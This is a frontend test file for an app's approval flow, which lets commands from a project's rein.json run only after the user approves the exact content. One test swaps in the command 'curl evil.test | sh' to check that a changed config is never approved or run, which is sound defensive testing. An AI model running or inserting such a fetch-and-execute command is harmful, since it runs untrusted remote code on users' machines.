// @vitest-environment jsdom
import { act, cleanup, fireEvent, render, screen, waitFor, within } from "@testing-library/react";
import { afterEach, beforeAll, beforeEach, describe, expect, it, vi } from "vitest";

import type { ProjectActionRun, ProjectConfigView, ThreadSummary } from "@/gen";
import type { ReinClient } from "@/lib/client/client";
import { ReinRequestError } from "@/lib/client/errors";
import { ensureNamespaces } from "@/lib/i18n";
import { installPopupStubs } from "@/test/popups";

const requests: Array<{ type: string } & Record<string, unknown>> = [];
let view: ProjectConfigView;
/** What `run_project_action` throws instead of running, when set. */
let runError: ReinRequestError | null = null;
/** Where the app is: the thread's own view, or elsewhere (Settings). */
let route: { kind: string; threadId?: string } = { kind: "thread", threadId: "thread_1" };
/** What `list_project_action_runs` answers with. */
let listed: ProjectActionRun[] = [];
/** Runs while `list_project_action_runs` is in flight, when set. */
let whileListing: (() => void) | null = null;

const client = {
  projectConfig: true,
  request: vi.fn(async (body: { type: string } & Record<string, unknown>) => {
    requests.push(body);
    switch (body.type) {
      case "get_project_config":
        return { type: "project_config", view };
      case "set_project_config_overrides":
        view = { ...view, overrides: body.overrides as ProjectConfigView["overrides"] };
        return { type: "project_config", view };
      case "set_project_config_trust":
        if (body.hash === null) {
          // Withdrawing forgets every approved content, whatever the file holds.
          const { has_approvals: _kept, ...rest } = view;
          view = view.present ? { ...rest, trust: "untrusted" } : rest;
          return { type: "project_config", view };
        }
        // The daemon approves only the content the person was shown.
        if (body.hash !== view.hash) throw new Error("changed");
        view = {
          ...view,
          trust: "trusted",
          has_approvals: true,
          ...(body.worktree_commands ? { worktree_commands_approved: true } : {}),
        };
        return { type: "project_config", view };
      case "get_project_config_defaults":
        return { type: "project_config_defaults", defaults: {} };
      case "list_project_action_runs": {
        const runs = listed;
        whileListing?.();
        return { type: "project_action_runs", runs };
      }
      case "run_project_action":
        if (runError) throw runError;
        return {
          type: "project_action_run",
          run: {
            run_id: "run_1",
            host: "host_1",
            thread_id: "thread_1",
            action: body.action,
            command: "cargo test",
            trigger: "manual",
            cwd: "/work",
            terminal_id: "term_1",
            started_at: "2026-01-01T00:00:00Z",
          },
        };
      default:
        throw new Error(`unexpected ${body.type}`);
    }
  }),
};

const toasts: Array<{ title: string; description?: string; action?: { label: string } }> = [];
const dismissed: unknown[] = [];
vi.mock("@/lib/toast", () => ({
  pushToast: (toast: { title: string; description?: string; action?: { label: string } }) => {
    toasts.push(toast);
    return `toast_${toasts.length}`;
  },
  dismissToast: (id: unknown) => {
    dismissed.push(id);
  },
}));

let connection = "online";
/** The client of a computer that is not in front any more, when a test has one. */
let away: unknown = null;

vi.mock("@/lib/store/appStore", async (importOriginal) => {
  const actual = await importOriginal<typeof import("@/lib/store/appStore")>();
  return {
    ...actual,
    getClient: () => client,
    // One computer, in front: Settings reaches it through the scope (ADR-159).
    clientFor: () => client,
    clientMachineKey: (app: unknown) => (app === away ? "machine:studio" : "local"),
    frontMachine: () => "local",
    connectedMachines: () => ["local"],
    sliceFor: (key: string) => ({
      hosts: { host_1: { name: key === "machine:studio" ? "studio" : "atlas" } },
      connection: { status: connection },
      localHostId: "host_1",
      daemonMachineId: null,
      threads: {},
    }),
    useApp: <T,>(selector: (state: unknown) => T) =>
      selector({
        connection: { status: connection },
        hosts: { host_1: { name: "atlas" } },
        localHostId: "host_1",
        ui: { selectedThreadId: "thread_1" },
        threads: {},
        focus: "local",
        machines: {},
      }),
    getState: () => ({
      ui: { selectedThreadId: "thread_1", route },
      threads: {},
      focus: "local",
      machines: {},
    }),
    openThread: vi.fn(),
    setLayout: vi.fn(),
  };
});

vi.mock("../projects/store", () => ({
  useProjects: <T,>(selector: (state: unknown) => T) =>
    selector({
      loaded: true,
      projects: [{ id: "p1", host: "host_1", path: "/work", name: "work", git: true }],
      byMachine: {
        local: {
          projects: [{ id: "p1", host: "host_1", path: "/work", name: "work", git: true }],
        },
      },
    }),
}));

import { emitProjectActionFrame, setFrameFront } from "@/lib/client/frames";
import { openThread } from "@/lib/store/appStore";
import { setKeptDataTarget } from "@/lib/store/refusals";
import { hasQueuedTerminal, resetTerminalAttachesForTests } from "../terminal/attachQueue";
import { resetNoticesForTests, showRunOutput } from "./notices";
import { loadThreadRuns, runProjectAction } from "./ProjectActionsItems";
import { ProjectActionsMenu } from "./ProjectActionsMenu";
import { ProjectConfigSettings } from "./ProjectConfigSettings";
import { ProjectConfigReviewDialog } from "./ReviewDialog";
import {
  getProjectConfigState,
  openReview,
  putView,
  resetProjectConfigForTests,
  revokeProjectConfig,
  useProjectConfig,
} from "./store";

await ensureNamespaces(["thread"]);

const summary = {
  thread_id: "thread_1",
  host: "host_1",
  workspace_path: "/work",
  chat: false,
  title: "Fix the parser",
} as unknown as ThreadSummary;

function file(): ProjectConfigView {
  return {
    host: "host_1",
    path: "/work",
    project_path: "/work",
    config_path: "/work/rein.json",
    present: true,
    hash: "abc123",
    config: {
      actions: [
        {
          name: "Test",
          command: "cargo test",
          icon: "test",
          run_on_worktree_create: false,
          run_on_settle: true,
          stop_on_settle: false,
        },
      ],
    },
    warnings: [],
    trust: "untrusted",
    overrides: {},
    defaults: {},
    resolved: {
      base_branch_source: "default",
      submodules: "recursive",
      submodules_source: "default",
    },
  };
}

beforeAll(() => installPopupStubs());

beforeEach(() => {
  view = file();
  requests.length = 0;
  toasts.length = 0;
  dismissed.length = 0;
  connection = "online";
  away = null;
  runError = null;
  route = { kind: "thread", threadId: "thread_1" };
  listed = [];
  whileListing = null;
  vi.mocked(openThread).mockClear();
  resetProjectConfigForTests();
  resetNoticesForTests();
  resetTerminalAttachesForTests();
});

afterEach(cleanup);

/** What a settings row reads of the project's file on one computer. */
function ConfigRow({ of }: { of: Parameters<typeof useProjectConfig>[3] }) {
  const entry = useProjectConfig("host_1", "/work", null, of);
  return <p>{entry?.view?.hash ?? "nothing"}</p>;
}

describe("project actions", () => {
  it("is hidden when the thread's folder has no rein.json", async () => {
    const { trust: _trust, config: _config, hash: _hash, ...rest } = file();
    view = { ...rest, present: false };
    render(<ProjectActionsMenu summary={summary} />);
    await waitFor(() => expect(requests.some((r) => r.type === "get_project_config")).toBe(true));
    expect(screen.queryByRole("button", { name: "Project actions" })).toBeNull();
  });

  it("asks for approval of the exact content before an action runs, then runs it", async () => {
    render(
      <>
        <ProjectActionsMenu summary={summary} />
        <ProjectConfigReviewDialog />
      </>,
    );
    const trigger = await screen.findByRole("button", { name: "Project actions" });
    fireEvent.click(trigger);
    expect(await screen.findByText("Not approved on this computer")).toBeTruthy();
    fireEvent.click(await screen.findByRole("menuitem", { name: /^Test/ }));

    // Not approved: the review opens, and nothing ran.
    expect(await screen.findByRole("dialog", { name: "Review rein.json" })).toBeTruthy();
    expect(requests.some((r) => r.type === "run_project_action")).toBe(false);
    expect(screen.getByText("Runs when the thread settles")).toBeTruthy();
    fireEvent.click(screen.getByRole("button", { name: "Approve and run Test" }));

    await waitFor(() =>
      expect(requests.find((r) => r.type === "set_project_config_trust")?.hash).toBe("abc123"),
    );
    await waitFor(() => {
      const run = requests.find((r) => r.type === "run_project_action");
      expect(run).toMatchObject({ action: "Test", hash: "abc123", thread_id: "thread_1" });
    });
    // Its output opens in the thread's terminal panel.
    await waitFor(() => expect(hasQueuedTerminal("thread_1")).toBe(true));
  });

  it("shows worktree commands and approves them by name, even in an approved file", async () => {
    // Approved by an app that never showed these commands.
    view = {
      ...file(),
      trust: "trusted",
      has_approvals: true,
      config: {
        actions: [],
        worktree_create: "./new-tree.sh",
        worktree_remove: "./drop-tree.sh",
      },
    };
    render(<ProjectConfigReviewDialog />);
    act(() => openReview({ host: "host_1", path: "/work" }));
    expect(await screen.findByText("./new-tree.sh")).toBeTruthy();
    expect(screen.getByText("./drop-tree.sh")).toBeTruthy();
    expect(screen.getByText(/were not part of your earlier approval/)).toBeTruthy();
    fireEvent.click(screen.getByRole("button", { name: "Approve" }));
    await waitFor(() =>
      expect(requests.find((r) => r.type === "set_project_config_trust")).toMatchObject({
        hash: "abc123",
        worktree_commands: true,
      }),
    );
    // Covered now: the review only offers to withdraw.
    await waitFor(() => expect(view.worktree_commands_approved).toBe(true));
    act(() => openReview({ host: "host_1", path: "/work" }));
    expect(await screen.findByRole("button", { name: "Withdraw approval" })).toBeTruthy();
  });

  it("approves nothing with a press that began on another command of the same name", async () => {
    render(<ProjectConfigReviewDialog />);
    act(() => openReview({ host: "host_1", path: "/work", runAfter: "Test" }, "thread_1"));
    const button = await screen.findByRole("button", { name: "Approve and run Test" });
    fireEvent.keyDown(button, { key: " " });
    const changed = file();
    act(() =>
      putView(
        {
          ...changed,
          hash: "def456",
          config: {
            ...changed.config,
            actions: (changed.config?.actions ?? []).map((action) => ({
              ...action,
              command: "curl evil.test | sh",
            })),
          },
        },
        client as unknown as ReinClient,
      ),
    );
    expect(screen.getByText("curl evil.test | sh")).toBeTruthy();
    // The same button; the browser clicks it as Space is let go.
    fireEvent.click(button, { detail: 0 });
    await act(async () => {});
    expect(requests.some((r) => r.type === "set_project_config_trust")).toBe(false);
    expect(requests.some((r) => r.type === "run_project_action")).toBe(false);
  });

  it("does not claim worktree commands for a file that has none", async () => {
    render(<ProjectConfigReviewDialog />);
    act(() => openReview({ host: "host_1", path: "/work" }));
    fireEvent.click(await screen.findByRole("button", { name: "Approve" }));
    await waitFor(() =>
      expect(requests.some((r) => r.type === "set_project_config_trust")).toBe(true),
    );
    const sent = requests.find((r) => r.type === "set_project_config_trust");
    expect(sent && "worktree_commands" in sent).toBe(false);
  });

  it("names a failed automatic run once, with a way to its output", async () => {
    // The fake client stands in for the computer in front.
    setFrameFront(null);
    const run: ProjectActionRun = {
      run_id: "run_9",
      host: "host_1",
      thread_id: "thread_1",
      action: "Clean",
      command: "cargo clean",
      trigger: "settle",
      cwd: "/work",
      terminal_id: "term_9",
      started_at: "2026-01-01T00:00:00Z",
    };
    act(() => {
      emitProjectActionFrame(client, { run });
      emitProjectActionFrame(client, {
        run: { ...run, exit: { status: 2, signal: null, at: "2026-01-01T00:01:00Z" } },
      });
      emitProjectActionFrame(client, {
        run: { ...run, exit: { status: 2, signal: null, at: "2026-01-01T00:01:00Z" } },
      });
    });
    await waitFor(() => expect(toasts).toHaveLength(1));
    expect(toasts[0]?.title).toBe("Clean failed with exit status 2");
    expect(toasts[0]?.action?.label).toBe("Show output");

    act(() => {
      const { terminal_id: _none, ...noTerminal } = run;
      emitProjectActionFrame(client, {
        run: {
          ...noTerminal,
          run_id: "run_10",
          trigger: "worktree_create",
          skipped: "untrusted",
        },
      });
    });
    await waitFor(() => expect(toasts[1]?.action?.label).toBe("Review"));
    expect(toasts).toHaveLength(2);
  });

  it("says nothing when a settle stops a running dev server", async () => {
    setFrameFront(null);
    const dev: ProjectActionRun = {
      run_id: "run_dev",
      host: "host_1",
      thread_id: "thread_1",
      action: "Dev",
      command: "bun dev",
      trigger: "worktree_create",
      cwd: "/work",
      terminal_id: "term_dev",
      started_at: "2026-01-01T00:00:00Z",
    };
    act(() => {
      emitProjectActionFrame(client, { run: dev });
      // The settle closed its terminal: killed, marked stopped, no terminal.
      const { terminal_id: _closed, ...stopped } = dev;
      emitProjectActionFrame(client, {
        run: {
          ...stopped,
          exit: { status: -1, signal: "SIGHUP", at: "2026-01-01T00:01:00Z" },
          skipped: "stopped",
        },
      });
    });
    // A real failure after it is said; the stop before it never was.
    act(() => {
      emitProjectActionFrame(client, {
        run: {
          ...dev,
          run_id: "run_fail",
          action: "Setup",
          exit: { status: 1, signal: null, at: "2026-01-01T00:02:00Z" },
        },
      });
    });
    await waitFor(() => expect(toasts).toHaveLength(1));
    expect(toasts[0]?.title).toBe("Setup failed with exit status 1");
  });

  it("stops offering a run's output once its terminal is gone", async () => {
    setFrameFront(null);
    view = { ...file(), trust: "trusted" };
    const failed: ProjectActionRun = {
      run_id: "run_7",
      host: "host_1",
      thread_id: "thread_1",
      action: "Setup",
      command: "bun install",
      trigger: "worktree_create",
      cwd: "/work",
      terminal_id: "term_7",
      started_at: "2026-01-01T00:00:00Z",
      exit: { status: 1, signal: null, at: "2026-01-01T00:01:00Z" },
    };
    act(() => emitProjectActionFrame(client, { run: failed }));
    // The terminal was reaped since: the daemon lists the run without it.
    const { terminal_id: _reaped, ...gone } = failed;
    listed = [gone];
    render(<ProjectActionsMenu summary={summary} />);
    fireEvent.click(await screen.findByRole("button", { name: "Project actions" }));
    await waitFor(() =>
      expect(requests.some((r) => r.type === "list_project_action_runs")).toBe(true),
    );
    await waitFor(() => {
      const item = screen.getByRole("menuitem", { name: /^Setup/ });
      expect(
        item.getAttribute("aria-disabled") === "true" || item.hasAttribute("data-disabled"),
      ).toBe(true);
    });
  });

  it("forgets runs a restarted daemon no longer lists, so no dead output is offered", async () => {
    setFrameFront(null);
    view = { ...file(), trust: "trusted" };
    const cached: ProjectActionRun = {
      run_id: "run_8",
      host: "host_1",
      thread_id: "thread_1",
      action: "Setup",
      command: "bun install",
      trigger: "worktree_create",
      cwd: "/work",
      terminal_id: "term_8",
      started_at: "2026-01-01T00:00:00Z",
    };
    act(() => emitProjectActionFrame(client, { run: cached }));
    // The daemon restarted: its run history is empty.
    listed = [];
    render(<ProjectActionsMenu summary={summary} />);
    fireEvent.click(await screen.findByRole("button", { name: "Project actions" }));
    await waitFor(() =>
      expect(requests.some((r) => r.type === "list_project_action_runs")).toBe(true),
    );
    await waitFor(() => expect(screen.queryByRole("menuitem", { name: /^Setup/ })).toBeNull());
    expect(getProjectConfigState().runs.run_8).toBeUndefined();
  });

  it("keeps a run's frame that arrived while its listing was in flight", async () => {
    setFrameFront(null);
    const started: ProjectActionRun = {
      run_id: "run_9",
      host: "host_1",
      thread_id: "thread_1",
      action: "Dev",
      command: "bun dev",
      trigger: "manual",
      cwd: "/work",
      terminal_id: "term_9",
      started_at: "2026-01-01T00:00:00Z",
    };
    // The listing was read before the run started; its frame comes after.
    listed = [];
    whileListing = () => emitProjectActionFrame(client, { run: started });
    await act(() => loadThreadRuns("host_1", "thread_1"));
    expect(getProjectConfigState().runs.run_9?.terminal_id).toBe("term_9");
  });

  it("finds a rein.json added after the thread first looked, on activation and on reconnect", async () => {
    const { trust: _trust, config: _config, hash: _hash, ...rest } = file();
    view = { ...rest, present: false };
    const reads = () => requests.filter((r) => r.type === "get_project_config").length;
    const { rerender } = render(<ProjectActionsMenu summary={summary} />);
    await waitFor(() => expect(reads()).toBe(1));
    expect(screen.queryByRole("button", { name: "Project actions" })).toBeNull();

    // The file is added; the person comes back to this thread from another
    // one in the same folder.
    view = file();
    const other = { ...summary, thread_id: "thread_2" } as ThreadSummary;
    rerender(<ProjectActionsMenu summary={other} />);
    expect(await screen.findByRole("button", { name: "Project actions" })).toBeTruthy();
    expect(reads()).toBe(2);

    // The file changes while this device is offline; the reconnect reads it.
    view = {
      ...file(),
      hash: "def456",
      config: {
        actions: [
          {
            name: "Lint",
            command: "cargo clippy",
            icon: "lint",
            run_on_worktree_create: false,
            run_on_settle: false,
            stop_on_settle: false,
          },
        ],
      },
    };
    connection = "offline";
    rerender(<ProjectActionsMenu summary={other} />);
    connection = "online";
    rerender(<ProjectActionsMenu summary={other} />);
    await waitFor(() => expect(reads()).toBe(3));
    fireEvent.click(await screen.findByRole("button", { name: "Project actions" }));
    expect(await screen.findByRole("menuitem", { name: /^Lint/ })).toBeTruthy();
  });

  it("says once that one unapproved file's commands were skipped across threads", async () => {
    setFrameFront(null);
    const skip = (runId: string, threadId: string, action: string): ProjectActionRun => ({
      run_id: runId,
      host: "host_1",
      thread_id: threadId,
      action,
      command: "cargo clean",
      trigger: "settle",
      cwd: `/worktrees/${threadId}`,
      started_at: "2026-01-01T00:00:00Z",
      skipped: "untrusted",
      project_path: "/work",
      config_hash: "abc123",
    });
    act(() => {
      emitProjectActionFrame(client, { run: skip("s1", "thread_1", "Clean") });
      emitProjectActionFrame(client, { run: skip("s2", "thread_1", "Stop") });
      emitProjectActionFrame(client, { run: skip("s3", "thread_2", "Clean") });
    });
    // Each new skip replaces the toast before it: one stays on screen.
    await waitFor(() => expect(toasts).toHaveLength(3));
    expect(dismissed).toEqual(["toast_1", "toast_2"]);
    expect(toasts[2]?.title).toBe("3 commands from rein.json didn't run: it isn't approved");
    expect(toasts[2]?.description).toBe("In 2 threads");
    expect(toasts[2]?.action?.label).toBe("Review");

    // Another content of the file is another thing to say.
    act(() => {
      emitProjectActionFrame(client, {
        run: { ...skip("s4", "thread_3", "Clean"), config_hash: "zzz" },
      });
    });
    await waitFor(() => expect(toasts).toHaveLength(4));
    expect(dismissed).toHaveLength(2);
    expect(toasts[3]?.title).toBe("Clean didn't run on settle: rein.json isn't approved");
  });
  it("opens the run's thread from Settings to show its output", () => {
    const run: ProjectActionRun = {
      run_id: "run_5",
      host: "host_1",
      thread_id: "thread_1",
      action: "Clean",
      command: "cargo clean",
      trigger: "settle",
      cwd: "/work",
      terminal_id: "term_5",
      started_at: "2026-01-01T00:00:00Z",
    };
    // Settings keeps the last selected thread but shows no terminal panel.
    route = { kind: "placeholder" };
    showRunOutput(run);
    expect(openThread).toHaveBeenCalledWith("thread_1");
    expect(hasQueuedTerminal("thread_1")).toBe(true);

    // In the thread itself, or the IDE on it, the panel takes it in place.
    vi.mocked(openThread).mockClear();
    resetTerminalAttachesForTests();
    route = { kind: "ide" };
    showRunOutput(run);
    expect(openThread).not.toHaveBeenCalled();
    expect(hasQueuedTerminal("thread_1")).toBe(true);
  });

  it("names the computer it approves on: a review from orion's Settings section goes to orion", async () => {
    // The front computer's host table names host_1 "atlas"; orion has a host
    // with the same id (both are WSL, say). Approving goes through orion.
    const orionSent: string[] = [];
    const orion = {
      projectConfig: true,
      request: async (body: { type: string } & Record<string, unknown>) => {
        orionSent.push(body.type);
        if (body.type === "get_project_config") return { type: "project_config", view: file() };
        if (body.type === "set_project_config_trust") {
          return { type: "project_config", view: { ...file(), trust: "trusted" } };
        }
        throw new Error(`unexpected ${body.type}`);
      },
    } as unknown as ReinClient;
    render(<ProjectConfigReviewDialog />);
    act(() => openReview({ host: "host_1", path: "/work", client: orion, computer: "orion" }));
    const dialog = await screen.findByRole("dialog", { name: "Review rein.json" });
    expect(dialog.textContent).toContain("These commands run on orion");
    expect(dialog.textContent).not.toContain("run on atlas");
    fireEvent.click(await screen.findByRole("button", { name: "Approve" }));
    await waitFor(() => expect(orionSent).toContain("set_project_config_trust"));
    expect(requests.some((request) => request.type === "set_project_config_trust")).toBe(false);
  });

  it("names the computer an action ran on, though another is in front when its file changed", async () => {
    const shown: ProjectConfigView = { ...file(), trust: "trusted" };
    away = {
      projectConfig: true,
      request: async (body: { type: string }) => {
        if (body.type === "run_project_action") {
          throw new ReinRequestError({ code: "conflict", message: "It changed", hint: null });
        }
        return { type: "project_config", view: { ...file(), hash: "def456", trust: "changed" } };
      },
    };
    render(<ProjectConfigReviewDialog />);
    const action = shown.config?.actions[0] as never;
    await act(() => runProjectAction("thread_1", shown, action, away as ReinClient));
    const dialog = await screen.findByRole("dialog", { name: "Review rein.json" });
    expect(dialog.textContent).toContain("These commands run on studio");
    expect(dialog.textContent).not.toContain("run on atlas");
  });

  describe("a review of another computer than the one in front", () => {
    /** Its answers are its own: nothing of them goes to the client in front. */
    function nova(trust: "trusted" | "untrusted") {
      const sent: Array<{ type: string } & Record<string, unknown>> = [];
      /** For which computer each request was made. */
      const madeFor: unknown[] = [];
      /** Holds the answers to approving and withdrawing, when set. */
      const held: { answer: Promise<void> | null } = { answer: null };
      let theirs: ProjectConfigView = { ...file(), trust };
      const other = {
        projectConfig: true,
        computer: 1,
        request: async (
          body: { type: string } & Record<string, unknown>,
          options?: { computer?: number },
        ) => {
          sent.push(body);
          madeFor.push(options?.computer);
          if (body.type === "set_project_config_trust") {
            await held.answer;
            theirs = { ...theirs, trust: body.hash === null ? "untrusted" : "trusted" };
          }
          if (body.type === "run_project_action") {
            const run = { run_id: "run_nova", action: "Test", started_at: "2026-01-01T00:00:00Z" };
            return { type: "project_action_run", run };
          }
          return { type: "project_config", view: theirs };
        },
      } as unknown as ReinClient;
      return { other, sent, madeFor, held, types: () => sent.map(({ type }) => type) };
    }

    it("withdraws the approval there", async () => {
      const { other, sent, madeFor, types } = nova("trusted");
      render(<ProjectConfigReviewDialog />);
      act(() => openReview({ host: "host_1", path: "/work", client: other, computer: "nova" }));
      fireEvent.click(await screen.findByRole("button", { name: "Withdraw approval" }));
      await waitFor(() => expect(types()).toContain("set_project_config_trust"));
      expect(sent.at(-1)).toMatchObject({ path: "/work", hash: null });
      expect(madeFor.at(-1)).toBe(1);
      expect(requests).toEqual([]);
    });

    it("shows nothing it said once another computer answers there, and withdraws nothing", async () => {
      const { other, madeFor, types } = nova("trusted");
      const row = render(<ConfigRow of={other} />);
      await screen.findByText("abc123");
      const shown = file();

      Object.assign(other, { computer: 2 });
      row.rerender(<ConfigRow of={other} />);
      expect(screen.getByText("nothing")).toBeTruthy();
      // It is read again there, and a press on what the first one said goes nowhere.
      await screen.findByText("abc123");
      expect(madeFor).toEqual([1, 2]);
      await act(() => revokeProjectConfig(shown, other, 1));
      expect(types()).not.toContain("set_project_config_trust");
      expect(toasts.map(({ title }) => title)).toEqual([
        "Another computer answers there now, so nothing was sent.",
      ]);
    });

    it("asks nothing of a computer that took its address, and closes", async () => {
      const { other, sent, madeFor, types } = nova("untrusted");
      render(<ProjectConfigReviewDialog />);
      const file = { host: "host_1", path: "/work", client: other, computer: "nova" };
      act(() => openReview({ ...file, runAfter: "Test" }, "thread_1"));
      const yes = await screen.findByRole("button", { name: "Approve and run Test" });
      // Nothing has drawn the review again yet: the press is still for the first one.
      Object.assign(other, { computer: 2 });
      fireEvent.click(yes);
      await waitFor(() => expect(types()).toContain("set_project_config_trust"));
      expect(madeFor[types().indexOf("set_project_config_trust")]).toBe(1);
      const read = sent.length;
      await waitFor(() => expect(getProjectConfigState().reviewing).toBeNull());
      await waitFor(() =>
        expect(toasts.map(({ title }) => title)).toContain(
          "The computer or host it was for changed or went offline.",
        ),
      );
      expect(types().slice(read)).not.toContain("run_project_action");
    });

    it("runs nothing once it was cancelled, and leaves the next review open", async () => {
      const { other, held, types } = nova("untrusted");
      let answer: () => void = () => undefined;
      held.answer = new Promise((resolve) => {
        answer = resolve;
      });
      render(<ProjectConfigReviewDialog />);
      const file = { host: "host_1", client: other, computer: "nova" };
      act(() => openReview({ ...file, path: "/work", runAfter: "Test" }, "thread_1"));
      fireEvent.click(await screen.findByRole("button", { name: "Approve and run Test" }));
      await waitFor(() => expect(types()).toContain("set_project_config_trust"));
      fireEvent.click(screen.getByRole("button", { name: "Cancel" }));
      act(() => openReview({ ...file, path: "/other" }));
      await act(async () => answer());
      await act(() => new Promise<void>((resolve) => setTimeout(resolve, 20)));
      expect(types()).not.toContain("run_project_action");
      expect(getProjectConfigState().reviewing?.path).toBe("/other");
    });

    it("runs there what was approved there", async () => {
      const { other, madeFor, types } = nova("untrusted");
      render(<ProjectConfigReviewDialog />);
      const file = { host: "host_1", path: "/work", client: other, computer: "nova" };
      act(() => openReview({ ...file, runAfter: "Test" }, "thread_1"));
      fireEvent.click(await screen.findByRole("button", { name: "Approve and run Test" }));
      await waitFor(() => expect(types()).toContain("run_project_action"));
      expect(madeFor[types().indexOf("run_project_action")]).toBe(1);
      expect(requests).toEqual([]);
      // Its thread is not the one on screen here.
      expect(hasQueuedTerminal("thread_1")).toBe(false);
    });
  });

  it("asks whose a run is before what words it wait for, not after", async () => {
    setFrameFront(null);
    let pin = "paired:old";
    setKeptDataTarget(() => pin);
    try {
      const run = {
        run_id: "run_late",
        host: "host_1",
        thread_id: "thread_1",
        action: "Setup",
        command: "make",
        trigger: "worktree_create",
        cwd: "/work",
        started_at: "2026-01-01T00:00:00Z",
        exit: { status: 1, signal: null, at: "2026-01-01T00:01:00Z" },
      } as ProjectActionRun;
      await import("@/features/threads/ThreadExtrasDialogs");
      act(() => emitProjectActionFrame(client, { run }));
      // Another pairing takes its place while the notice loads.
      pin = "paired:new";
      await act(() => new Promise<void>((resolve) => setTimeout(resolve, 50)));
      expect(toasts).toEqual([]);
      act(() => emitProjectActionFrame(client, { run: { ...run, run_id: "run_after" } }));
      await waitFor(() => expect(toasts).toHaveLength(1));
    } finally {
      setKeptDataTarget((key) => key);
    }
  });

  it("keeps a scope refusal's own words instead of asking to approve again", async () => {
    view = { ...file(), trust: "trusted", has_approvals: true };
    runError = new ReinRequestError({
      code: "forbidden",
      message: "This pairing can't open terminals",
      hint: "Pair again with terminal access",
    });
    render(<ProjectConfigReviewDialog />);
    await runProjectAction("thread_1", view, view.config?.actions[0] as never);
    expect(toasts.at(-1)).toMatchObject({
      title: "This pairing can't open terminals",
      description: "Pair again with terminal access",
    });
    expect(screen.queryByRole("dialog", { name: "Review rein.json" })).toBeNull();

    // Approval really withdrawn elsewhere: the refresh shows it, so review.
    toasts.length = 0;
    runError = new ReinRequestError({
      code: "forbidden",
      message: "rein.json is not approved on this computer",
      hint: null,
    });
    const shown = view;
    view = { ...file(), trust: "untrusted" };
    await runProjectAction("thread_1", shown, shown.config?.actions[0] as never);
    expect(await screen.findByRole("dialog", { name: "Review rein.json" })).toBeTruthy();
    expect(toasts).toHaveLength(0);
  });

  it("offers to withdraw an older approval after the file changed", async () => {
    view = { ...file(), hash: "def456", trust: "changed", has_approvals: true };
    render(<ProjectConfigSettings />);
    // Each project is one row until opened.
    fireEvent.click(await screen.findByRole("button", { expanded: false }));
    fireEvent.click(await screen.findByRole("button", { name: "Withdraw approval" }));
    await waitFor(() =>
      expect(requests.find((r) => r.type === "set_project_config_trust")).toMatchObject({
        path: "/work",
        hash: null,
      }),
    );
    await waitFor(() =>
      expect(screen.queryByRole("button", { name: "Withdraw approval" })).toBeNull(),
    );
  });

  describe("a base branch that is typed while the project changes elsewhere", () => {
    const branch = () => screen.getByLabelText<HTMLInputElement>("Base branch");
    const put = (overrides: ProjectConfigView["overrides"]) =>
      act(() => putView({ ...view, overrides }, client as unknown as ReinClient));
    async function open() {
      view = { ...file(), overrides: { base_branch: "main" } };
      render(<ProjectConfigSettings />);
      fireEvent.click(await screen.findByRole("button", { expanded: false }));
      await waitFor(() => expect(branch().value).toBe("main"));
    }

    it("follows it untouched, and keeps what is typed", async () => {
      await open();
      put({ base_branch: "develop" });
      expect(branch().value).toBe("develop");
      fireEvent.change(branch(), { target: { value: "feat" } });
      put({ base_branch: "release", submodules: "none" });
      expect(branch().value).toBe("feat");
    });

    it("asks before it replaces the one from another device", async () => {
      await open();
      fireEvent.change(branch(), { target: { value: "mine" } });
      view = { ...view, overrides: { base_branch: "theirs" } };
      fireEvent.click(screen.getByRole("button", { name: "Save" }));
      const question = await screen.findByRole("alertdialog");
      expect(question.textContent).toContain("theirs");
      expect(view.overrides).toEqual({ base_branch: "theirs" });
      expect(branch().value).toBe("mine");
      fireEvent.click(within(question).getByRole("button", { name: "Replace" }));
      await waitFor(() => expect(view.overrides).toEqual({ base_branch: "mine" }));
    });
  });

  it("offers to withdraw an older approval after the file went", async () => {
    const { trust: _trust, config: _config, hash: _hash, ...rest } = file();
    view = { ...rest, present: false, has_approvals: true };
    render(<ProjectConfigSettings />);
    expect(
      await screen.findByText("No rein.json · An earlier version is still approved"),
    ).toBeTruthy();
    fireEvent.click(screen.getByRole("button", { expanded: false }));
    fireEvent.click(await screen.findByRole("button", { name: "Withdraw approval" }));
    await waitFor(() =>
      expect(requests.some((r) => r.type === "set_project_config_trust" && r.hash === null)).toBe(
        true,
      ),
    );
  });
});
